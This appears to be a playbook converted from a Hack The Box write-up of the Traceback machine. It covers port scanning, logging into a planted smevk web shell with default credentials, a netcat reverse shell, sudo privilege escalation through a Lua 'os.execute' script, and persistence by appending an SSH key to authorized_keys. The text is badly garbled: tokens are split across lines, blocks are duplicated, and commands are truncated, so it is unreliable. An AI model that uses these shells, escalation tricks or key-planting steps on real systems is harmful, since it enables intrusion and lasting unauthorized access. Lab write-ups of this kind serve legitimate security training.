# Traceback

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4E87BEBE7607662E`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Traceback/HTB_Traceback-d0n601.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Traceback/HTB_Traceback-d0n601.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Traceback is an easy level box. It’s one of the first boxes on which I’ve been able to get user and root in one sitting. There’s a little bit of OSINT and guess work involved in the initial foothold, and the user/root portions aren’t too difficult at all. The theme of the box is that it has already been compro- mised by another hacker (Xh4H who authoried the box), and you seem to be retracing their steps while gaining user and root flags.

## Concept

Traceback is an easy level box. It’s one of the first boxes on which I’ve been able to get user and root in one sitting. There’s a little bit of OSINT and guess work involved in the initial foothold, and the user/root portions aren’t too difficult at all. The theme of the box is that it has already been compro- mised by another hacker (Xh4H who authoried the box), and you seem to be retracing their steps while gaining user and root flags.

## Objective

Reproduce the documented solution for Traceback and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Port Scan: Nmap
- Port Scan: Nmap (command 2)
- Initial foothold
- User Flag

## Tools

nmap, wget, netcat, python, file

## Phases

### recon: Port Scan: Nmap

We begin our reconnaissance by running a port scan with Nmap, checking default scripts and testing for vulnerabilities. 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 The only open ports on the machine are 22 and 80 . These are all we’ll need to proceed through the rest of the box. so let’s take a look at what’s on the web port. Ryan Kozak 3 Hack The Box - Traceback 2020-04-10 Port 80 Browsing to the website we can see that it’s been defaced, and apparently they’ve left a backdoor somewhere. Figur

```bash
Nmap scan report
for
{target_ip}
```

**Expected:** root@kali
:~#
nmap
-
sVC
{target_ip}
...
Starting Nmap
7.80 (
https
:
//nmap.org ) at 2020-04-09 18:54 EDT
...
Host is up
(0.084
s latency
).
...
Not shown
: 998
closed ports
...
PORT
STATE SERVICE VERSION
...
22/
tcp open
ssh
OpenSSH
7.6
p1 Ubuntu
4
ubuntu0
.3 (
Ubuntu Linux
;
protocol
2.0)
...
|
ssh
-
hostkey
:
...
|
2048 96:25:51:8
e
:6
c
:83:07:48:
ce
:11:4
b
:1
f
:
e5
:6
d
:8
a
:28 (
RSA
)
...
|
256 54:
bd
:46:71:14:
bd
:
b2
:42:
a1
:
b6
:
b0
:2
d
:94:14:3
b
:0
d
(
ECDSA
)
...
|
_
256 4
d
:
c3
:
f8
:52:
b8
:85:
ec
:9
c
:3
e
:4
d
:57:2
c
:4
a
:82:
fd
:86 (
ED25519
)
...
80/
tcp open
http
Apache httpd
2.4.29 ((
Ubuntu
))
...
|
_http
-
server
-
header
:
Apache
/2.4.29 (
Ubuntu
)
...
|
_http
-
title
:
Help us
...
Service Info
:
OS
:
Linux
;
CPE
:
cpe
:/
o
:
linux
:
linux_kernel
...
Service detection performed
.
Please report any incorrect results at
https
:
//nmap.org/submit/ .
...

...

...

This site has been owned

...

I have left a backdoor for all the net
.
FREE INTERNETZZZ

...
 -
Xh4H
- 
...

...

...

...

### recon: Port Scan: Nmap (command 2)

We begin our reconnaissance by running a port scan with Nmap, checking default scripts and testing for vulnerabilities. 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 The only open ports on the machine are 22 and 80 . These are all we’ll need to proceed through the rest of the box. so let’s take a look at what’s on the web port. Ryan Kozak 3 Hack The Box - Traceback 2020-04-10 Port 80 Browsing to the website we can see that it’s been defaced, and apparently they’ve left a backdoor somewhere. Figur

```bash
Nmap done
: 1
IP address
(1
host up
)
scanned in
13.35
seconds
```

**Expected:** root@kali
:~#
nmap
-
sVC
{target_ip}
...
Starting Nmap
7.80 (
https
:
//nmap.org ) at 2020-04-09 18:54 EDT
...
Host is up
(0.084
s latency
).
...
Not shown
: 998
closed ports
...
PORT
STATE SERVICE VERSION
...
22/
tcp open
ssh
OpenSSH
7.6
p1 Ubuntu
4
ubuntu0
.3 (
Ubuntu Linux
;
protocol
2.0)
...
|
ssh
-
hostkey
:
...
|
2048 96:25:51:8
e
:6
c
:83:07:48:
ce
:11:4
b
:1
f
:
e5
:6
d
:8
a
:28 (
RSA
)
...
|
256 54:
bd
:46:71:14:
bd
:
b2
:42:
a1
:
b6
:
b0
:2
d
:94:14:3
b
:0
d
(
ECDSA
)
...
|
_
256 4
d
:
c3
:
f8
:52:
b8
:85:
ec
:9
c
:3
e
:4
d
:57:2
c
:4
a
:82:
fd
:86 (
ED25519
)
...
80/
tcp open
http
Apache httpd
2.4.29 ((
Ubuntu
))
...
|
_http
-
server
-
header
:
Apache
/2.4.29 (
Ubuntu
)
...
|
_http
-
title
:
Help us
...
Service Info
:
OS
:
Linux
;
CPE
:
cpe
:/
o
:
linux
:
linux_kernel
...
Service detection performed
.
Please report any incorrect results at
https
:
//nmap.org/submit/ .
...

...

...

This site has been owned

...

I have left a backdoor for all the net
.
FREE INTERNETZZZ

...
 -
Xh4H
- 
...

...

...

...

### exploitation: Initial foothold

Trying each shell in the repository we eventually find that is the backdoor. This is the second to last shell in the repository. Ryan Kozak 5 Hack The Box - Traceback 2020-04-10 Figure 3: We found the backdoor, but it’s closed. There’s a login page to , but it turns out that the credentials are simply . That was my first guess. Figure 4: We’re in through the backdoor. Ryan Kozak 6 Hack The Box - Traceback 2020-04-10

**Expected:** http
:{target_ip}/
smevk
.
php
...
smevk
admin
:
admin

### flag_recovery: User Flag

I’m a n00b, so I haven’t used many web shells besides and . As I explored the features of I came to find some of them quite useful. The menu includes Sec. Info , Files , Console , Bypasser , Safe Mode , String tools , Import Scripts , Network , Readable Dirs , Defacer , Code Injector , Domains , and logout button . A lot of these features seemed neat but the only ones I really utilized are the file explorer and the file uploader. Navigating directly to the directory we see two users and . Figure

```bash
nc
-
lvp
4444
```

**Expected:** c99
p0wny
...
smevk
...
/
home
sysadmin
webadmin
...
/
home
...
webadmin
sysadmin
...
/
home
/
webadmin
note
...
.
txt
.
bash_history
...
note
.
txt
...
note
.
txt
...
.
bash_history
...
.
bash_history
sysadmin
...
privesc
.
lua
...
.
bash_history
...
os
.
execute
(
"/bin/sh"
)
...
sysadmin
...
x
.
php
http
:{target_ip}/
x
.
php
...
x
.
php
...
root@kali
:~#
nc
-
lvp
4444
...
listening on
[
any
] 4444 ...
...
connect to
[{target_ip}]
from traceback
.
htb
[{target_ip}] 47416
...
Linux traceback
4.15.0-58-
generic
#64-
Ubuntu SMP Tue Aug
6 11:12:41
UTC
2019
x86_64 x86_64 x86_64 GNU
/
Linux
...
11:44:37
up
1:45,
0
users
,
load average
: 0.00, 0.01, 0.00
...
USER
TTY
FROM
LOGIN@
IDLE
JCPU
PCPU WHAT
...
uid
=1000(
webadmin
)
gid
=1000(
webadmin
)
groups
=1000(
webadmin
),24(
cdrom
)
,30(
dip
),46(
plugdev
),111(
lpadmin
),112(
sambashare
)
...
/
bin
/
sh
: 0:
can
't access tty; job control turned off
...
$
...
sysadmin
...
$ echo
"os.execute('/bin/bash')"
>
privesc
.
lua
...
$ sudo
-
u sysadmin
/
home
/
sysadmin
/
luvit privesc
.
lua
...
sysadmin
...
cd
/
home
/
sysadmin
...
82
f71c69e2692140bd21f923d0707f05

### flag_recovery: User Flag (command 2)

I’m a n00b, so I haven’t used many web shells besides and . As I explored the features of I came to find some of them quite useful. The menu includes Sec. Info , Files , Console , Bypasser , Safe Mode , String tools , Import Scripts , Network , Readable Dirs , Defacer , Code Injector , Domains , and logout button . A lot of these features seemed neat but the only ones I really utilized are the file explorer and the file uploader. Navigating directly to the directory we see two users and . Figure

```bash
sh
:
turning off NDELAY mode
```

**Expected:** c99
p0wny
...
smevk
...
/
home
sysadmin
webadmin
...
/
home
...
webadmin
sysadmin
...
/
home
/
webadmin
note
...
.
txt
.
bash_history
...
note
.
txt
...
note
.
txt
...
.
bash_history
...
.
bash_history
sysadmin
...
privesc
.
lua
...
.
bash_history
...
os
.
execute
(
"/bin/sh"
)
...
sysadmin
...
x
.
php
http
:{target_ip}/
x
.
php
...
x
.
php
...
root@kali
:~#
nc
-
lvp
4444
...
listening on
[
any
] 4444 ...
...
connect to
[{target_ip}]
from traceback
.
htb
[{target_ip}] 47416
...
Linux traceback
4.15.0-58-
generic
#64-
Ubuntu SMP Tue Aug
6 11:12:41
UTC
2019
x86_64 x86_64 x86_64 GNU
/
Linux
...
11:44:37
up
1:45,
0
users
,
load average
: 0.00, 0.01, 0.00
...
USER
TTY
FROM
LOGIN@
IDLE
JCPU
PCPU WHAT
...
uid
=1000(
webadmin
)
gid
=1000(
webadmin
)
groups
=1000(
webadmin
),24(
cdrom
)
,30(
dip
),46(
plugdev
),111(
lpadmin
),112(
sambashare
)
...
/
bin
/
sh
: 0:
can
't access tty; job control turned off
...
$
...
sysadmin
...
$ echo
"os.execute('/bin/bash')"
>
privesc
.
lua
...
$ sudo
-
u sysadmin
/
home
/
sysadmin
/
luvit privesc
.
lua
...
sysadmin
...
cd
/
home
/
sysadmin
...
82
f71c69e2692140bd21f923d0707f05

### flag_recovery: User Flag (command 3)

I’m a n00b, so I haven’t used many web shells besides and . As I explored the features of I came to find some of them quite useful. The menu includes Sec. Info , Files , Console , Bypasser , Safe Mode , String tools , Import Scripts , Network , Readable Dirs , Defacer , Code Injector , Domains , and logout button . A lot of these features seemed neat but the only ones I really utilized are the file explorer and the file uploader. Navigating directly to the directory we see two users and . Figure

```bash
whoami
```

**Expected:** c99
p0wny
...
smevk
...
/
home
sysadmin
webadmin
...
/
home
...
webadmin
sysadmin
...
/
home
/
webadmin
note
...
.
txt
.
bash_history
...
note
.
txt
...
note
.
txt
...
.
bash_history
...
.
bash_history
sysadmin
...
privesc
.
lua
...
.
bash_history
...
os
.
execute
(
"/bin/sh"
)
...
sysadmin
...
x
.
php
http
:{target_ip}/
x
.
php
...
x
.
php
...
root@kali
:~#
nc
-
lvp
4444
...
listening on
[
any
] 4444 ...
...
connect to
[{target_ip}]
from traceback
.
htb
[{target_ip}] 47416
...
Linux traceback
4.15.0-58-
generic
#64-
Ubuntu SMP Tue Aug
6 11:12:41
UTC
2019
x86_64 x86_64 x86_64 GNU
/
Linux
...
11:44:37
up
1:45,
0
users
,
load average
: 0.00, 0.01, 0.00
...
USER
TTY
FROM
LOGIN@
IDLE
JCPU
PCPU WHAT
...
uid
=1000(
webadmin
)
gid
=1000(
webadmin
)
groups
=1000(
webadmin
),24(
cdrom
)
,30(
dip
),46(
plugdev
),111(
lpadmin
),112(
sambashare
)
...
/
bin
/
sh
: 0:
can
't access tty; job control turned off
...
$
...
sysadmin
...
$ echo
"os.execute('/bin/bash')"
>
privesc
.
lua
...
$ sudo
-
u sysadmin
/
home
/
sysadmin
/
luvit privesc
.
lua
...
sysadmin
...
cd
/
home
/
sysadmin
...
82
f71c69e2692140bd21f923d0707f05

### flag_recovery: Root Flag

Before we start trying to escalate privileges to root we’re going to get a proper ssh session going on the box so that we don’t have to work within this reverse shell. To do so we’ll simply add our public key to . Ryan Kozak 9 Hack The Box - Traceback 2020-04-10 1 2 Now we’ll ssh back into the box as . Figure 10: ssh’ing back in as and launching bash. To monitor the running processes we’ll download pspy from our Kali box’s Apache server into the directory of the machine. 1 2 3 4 5 6 7 8 9 10 11

```bash
echo
"ssh-rsa
AAAAB3NzaC1yc2EAAAADAQABAAABgQCx7eDPx1R6wLygP7rzBH7L0PdPeMbZU1pyFpOJN45DuXiaor1bx2DksSKwNNPI7TiiTTNWplVdDGcW4p
/ISVOoXLEP0W99QH8MB57HnMFShpuhNNJCCfhfLS1FEfD+iApR3RTZXnv13SBb/
gLq21idHfBMes6A7Ba9Eba2gBbeWoIBF27PDXZER076r6LGHFdjHWFMJrdMOPDqdzYefBIVkGgbHqVRb0bd7IKi6NEMcAzL12BYnmIAXnJ789L
+
qDxGRam3hcImhV2mHpXpNJaunj9AUydxHgaKMY97x9REND2YGBPiCowb60qQTwDtIKfTEsAUOxJ6vQWVbdkxEsOr4HDe8azY30pL9vBjv8DT0rvC7ndVfy
+maZ33sb/tvsVm5cw8mJZRnB/SEkHn4atDwR2CiX/FlWSmCV8s90bKBcRgJyW5+
z7MyBTJ95g5hgGOpk20JEyl+P+
EyZEai7l4j5ToCYnfmCX0ZdR3XNT3yI8oweCiRraHeiaqnn3Guxk= root@kali
```

**Expected:** /
home
/
sysadmin
/.
ssh
/
authorized_keys
...
"
>> ~/.
ssh
/
authorized_keys
...
sysadmin
...
sysadmin
...
/
tmp
...
sysadmin@traceback
:~
$ cd
/
tmp
...
sysadmin@traceback
:/
tmp$ wget http
:
//{target_ip}/pspy64
...
--2020-04-10 12:40:27--
http
:
//{target_ip}/pspy64
...
Connecting to
{target_ip}:80...
connected
.
...
HTTP request sent
,
awaiting response
... 200
OK
...
Length
: 3078592 (2.9
M
)
...
Saving to
: ‘’
pspy64
...
pspy64
100%[=================================================================>]
2.94
M
808
KB
/
s
in
4.9
s
...
2020-04-10 12:40:32 (611
KB
/
s
) - ‘’
pspy64 saved
[3078592/3078592]
...
sysadmin@traceback
:/
tmp$
...
/
etc
/.
update
-
motd
.
d
/
...
/
etc
/.
update
-
motd
.
d
...
sysadmin
...
sysadmin@traceback
:/
etc
/
update
-
motd
.
d$ ls
-
lah
...
total
32
K
...
drwxr
-
xr
-
x
2
root sysadmin
4.0
K Aug
27
2019 .
...
drwxr
-
xr
-
x
80
root root
4.0
K Mar
16 03:55 ..
...
-
rwxrwxr
-
x
1
root sysadmin
981
Apr
10 12:47 00-
header
...
-
rwxrwxr
-
x
1
root sysadmin
982
Apr
10 12:47 10-
help
-
text
...
-
rwxrwxr
-
x
1
root sysadmin
4.2
K Apr
10 12:47 50-
motd
-
news
...
-
rwxrwxr
-
x
1
root sysadmin
604
Apr
10 12:47 80-
esm
...
-
rwxrwxr
-
x
1
root sysadmin
299

### flag_recovery: Root Flag (command 2)

Before we start trying to escalate privileges to root we’re going to get a proper ssh session going on the box so that we don’t have to work within this reverse shell. To do so we’ll simply add our public key to . Ryan Kozak 9 Hack The Box - Traceback 2020-04-10 1 2 Now we’ll ssh back into the box as . Figure 10: ssh’ing back in as and launching bash. To monitor the running processes we’ll download pspy from our Kali box’s Apache server into the directory of the machine. 1 2 3 4 5 6 7 8 9 10 11

```bash
cat
/
root
/
```

**Expected:** /
home
/
sysadmin
/.
ssh
/
authorized_keys
...
"
>> ~/.
ssh
/
authorized_keys
...
sysadmin
...
sysadmin
...
/
tmp
...
sysadmin@traceback
:~
$ cd
/
tmp
...
sysadmin@traceback
:/
tmp$ wget http
:
//{target_ip}/pspy64
...
--2020-04-10 12:40:27--
http
:
//{target_ip}/pspy64
...
Connecting to
{target_ip}:80...
connected
.
...
HTTP request sent
,
awaiting response
... 200
OK
...
Length
: 3078592 (2.9
M
)
...
Saving to
: ‘’
pspy64
...
pspy64
100%[=================================================================>]
2.94
M
808
KB
/
s
in
4.9
s
...
2020-04-10 12:40:32 (611
KB
/
s
) - ‘’
pspy64 saved
[3078592/3078592]
...
sysadmin@traceback
:/
tmp$
...
/
etc
/.
update
-
motd
.
d
/
...
/
etc
/.
update
-
motd
.
d
...
sysadmin
...
sysadmin@traceback
:/
etc
/
update
-
motd
.
d$ ls
-
lah
...
total
32
K
...
drwxr
-
xr
-
x
2
root sysadmin
4.0
K Aug
27
2019 .
...
drwxr
-
xr
-
x
80
root root
4.0
K Mar
16 03:55 ..
...
-
rwxrwxr
-
x
1
root sysadmin
981
Apr
10 12:47 00-
header
...
-
rwxrwxr
-
x
1
root sysadmin
982
Apr
10 12:47 10-
help
-
text
...
-
rwxrwxr
-
x
1
root sysadmin
4.2
K Apr
10 12:47 50-
motd
-
news
...
-
rwxrwxr
-
x
1
root sysadmin
604
Apr
10 12:47 80-
esm
...
-
rwxrwxr
-
x
1
root sysadmin
299

### analysis: Conclusion

This box was fairly easy, which was nice because it’s rated as such. I enjoyed the theme of it, another hacker has compromised the machine and left messages around. Getting the user flag was really straight forward given the file telling us exactly what to do. The path to root was extremely similar to the Writeup box, and because of that it was kind of a breeze. It was quick and fairly fun, and that’s it.

**Expected:** .
bash_history

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Traceback/HTB_Traceback-d0n601.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Traceback/HTB_Traceback-d0n601.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
